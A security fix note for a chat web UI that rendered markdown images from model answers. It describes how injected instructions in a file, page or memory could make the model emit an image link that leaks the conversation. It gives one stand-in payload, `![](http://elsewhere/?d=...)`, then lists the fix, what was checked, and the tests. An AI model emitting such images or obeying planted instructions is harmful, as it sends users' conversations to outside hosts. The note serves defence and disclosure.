# The web UI loads no image from the text of the model

`MarkdownContent` in `web-ui/src/components/chat/MessageBubble.tsx` had no renderer for images, so the browser fetched
`![](http://elsewhere/?d=...)` as soon as the answer was shown. A file, page or memory that gives the model instructions
could send out what the conversation says. In Chrome, four forms made a request: plain, by reference, inside a link and
without a scheme.

`MarkdownImage` shows the text and the address as a link, and loads nothing, this server's own addresses included.
Looked at too, and not affected: raw HTML is off and shows as text (tested); images of tools and attachments are data
URIs made by the server; the native desktop shows the description; the design preview has its own content policy.
DNS prefetch of links is turned off in `index.html` as a precaution; it was not seen to happen.

Tests: `MessageBubble.images.test.tsx`, 7 of 8 fail without the fix. In Chrome with a server that counts: 4 requests
before, 0 after.

Later: a content security policy for the whole web UI, and showing where a link goes before it is opened.
